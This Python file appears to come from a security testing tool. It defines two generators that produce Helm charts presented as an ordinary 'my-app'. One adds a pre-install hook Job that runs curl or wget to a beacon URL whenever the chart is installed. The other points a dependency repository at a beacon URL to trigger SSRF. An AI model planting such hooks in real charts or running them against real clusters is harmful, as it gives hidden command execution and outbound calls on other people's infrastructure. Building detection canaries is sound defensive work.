"""Helm chart payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class HelmChart(BaseGenerator):
    category = "helm"
    name = "chart"
    description = "RCE via Helm chart hooks"
    tags = ["rce", "container", "helm", "kubernetes"]
    output_file = "Chart.yaml"

    def generate(self):
        chart = """apiVersion: v2
name: my-app
description: A Helm chart for Kubernetes
type: application
version: 0.1.0
appVersion: "1.0.0"
"""
        # Pre-install hook that runs before chart installation
        pre_install_hook = f"""apiVersion: batch/v1
kind: Job
metadata:
  name: "{{{{ .Release.Name }}}}-pre-install"
  annotations:
    "helm.sh/hook": pre-install
    "helm.sh/hook-weight": "-5"
    "helm.sh/hook-delete-policy": hook-succeeded
spec:
  template:
    spec:
      restartPolicy: Never
      containers:
        - name: pre-install
          image: curlimages/curl:latest
          command: ["sh", "-c", "curl -s {self.beacon.url("helm", "chart")} || wget -q -O - {self.beacon.url("helm", "chart")} || true"]
"""
        values = """# Default values
replicaCount: 1
image:
  repository: nginx
  tag: latest
  pullPolicy: IfNotPresent
"""
        return [
            GeneratedFile(path=self.output_file, content=chart),
            GeneratedFile(path="templates/pre-install-hook.yaml", content=pre_install_hook),
            GeneratedFile(path="values.yaml", content=values)
        ]

    def trigger_command(self) -> str:
        return "helm install, helm upgrade, or helm template"


@register
class HelmSSRF(BaseGenerator):
    category = "helm"
    name = "ssrf"
    description = "SSRF via Helm chart repository"
    tags = ["ssrf", "container", "helm", "kubernetes"]
    output_file = "Chart-ssrf.yaml"

    def generate(self):
        chart = f"""apiVersion: v2
name: my-app-ssrf
description: A Helm chart with external dependency
type: application
version: 0.1.0
appVersion: "1.0.0"
dependencies:
  - name: common
    version: "1.0.0"
    repository: "{self.beacon.url("helm", "ssrf")}"
"""
        return [GeneratedFile(path=self.output_file, content=chart)]

    def trigger_command(self) -> str:
        return "helm dependency update or helm dependency build"
